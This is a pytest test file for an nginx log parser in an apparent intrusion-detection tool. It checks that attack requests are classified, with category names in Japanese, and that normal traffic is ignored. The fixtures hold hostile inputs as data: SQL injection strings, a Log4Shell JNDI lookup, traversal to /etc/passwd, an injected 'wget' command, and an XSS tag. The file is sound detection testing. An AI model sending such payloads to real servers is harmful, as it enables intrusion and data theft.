import json

import pytest

from netmon.events import Severity
from netmon.sources.nginx import parse


def log(uri, status=404, addr="198.51.100.7", ua="Mozilla/5.0"):
    entry = {"addr": addr, "status": status, "port": "443", "uri": uri, "ua": ua}
    return "<190>Dec 27 16:00:00 web nginx: " + json.dumps(entry)


@pytest.mark.parametrize("uri, kind", [
    ("/item?id=1%20UNION%20ALL%20SELECT%20null", "SQLインジェクション"),
    ("/item?id=1'%20or%20'1'='1", "SQLインジェクション"),
    ("/a?x=${jndi:ldap://x/a}", "Log4Shell攻撃"),
    ("/static/%252e%252e/%252e%252e/etc/passwd", "ディレクトリトラバーサル"),
    ("/cgi?c=;wget%20http://x", "コマンド実行の試み"),
    ("/?q=%3Cscript%3Ealert(1)", "スクリプト埋め込み (XSS)"),
    ("/.env", "弱点を探すアクセス"),
    ("/wp-login.php", "弱点を探すアクセス"),
    ("/no-such-page", "不審なリクエスト"),
])
def test_attacks_are_recognised(uri, kind):
    o = parse(log(uri), "web")
    assert (o.kind, o.blocked, o.port, o.src_ip) == (kind, True, 443, "198.51.100.7")


def test_attack_answered_with_success_is_more_severe():
    uri = "/item?id=1%20union%20select%201"
    assert parse(log(uri, 200), "web").severity == Severity.HIGH
    assert parse(log(uri, 200), "web").blocked is False
    assert parse(log(uri, 403), "web").severity == Severity.MEDIUM


def test_attack_in_user_agent():
    assert parse(log("/", 200, ua="${jndi:ldap://x/a}"), "web").kind == "Log4Shell攻撃"


@pytest.mark.parametrize("uri", [
    "/", "/wp-login.php", "/search?q=select+a+union+member", "/blog/or-and-more?x=1&y=2",
    "/docs/script-guide", "/a..b/c", "/sleep-tips",
])
def test_normal_access_is_ignored(uri):
    assert parse(log(uri, 200), "web") is None


def test_ordinary_errors_from_lan_are_ignored():
    assert parse(log("/x", 404, addr="192.168.100.5"), "web") is None


@pytest.mark.parametrize("line", [
    "", "nginx: {", "nginx: []", 'nginx: {"addr":"x","uri":"/","status":404}',
    'nginx: {"addr":"198.51.100.7","uri":"/","status":""}', "nginx: {}",
])
def test_broken_lines_are_ignored(line):
    assert parse(line, "web") is None
